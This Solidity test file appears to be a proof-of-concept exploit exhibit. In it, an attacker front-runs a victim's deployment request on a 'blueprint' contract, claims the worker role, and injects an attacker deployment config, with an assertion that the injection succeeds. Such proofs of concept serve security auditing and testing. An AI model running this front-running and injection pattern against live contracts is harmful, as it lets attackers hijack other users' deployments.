// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_397_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xCAFE);
        address attacker = vm.addr(0xB0B);
        bytes32 pid = bytes32(uint256(0x1234));

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Admin enables mockToken as payment token and sets update cost to zero.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Victim creates a deployment request.
        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://server.example"
        );

        // Attacker front-runs submitDeploymentRequest and becomes the worker.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Attacker attempts to inject a new deployment config as the claimed worker.
        vm.prank(attacker);
        bool ok;
        try blueprint.updateWorkerDeploymentConfig(
            address(mockToken), pid, requestID, "attacker-injected-config"
        ) {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "attacker could not inject deployment config");
    }
}
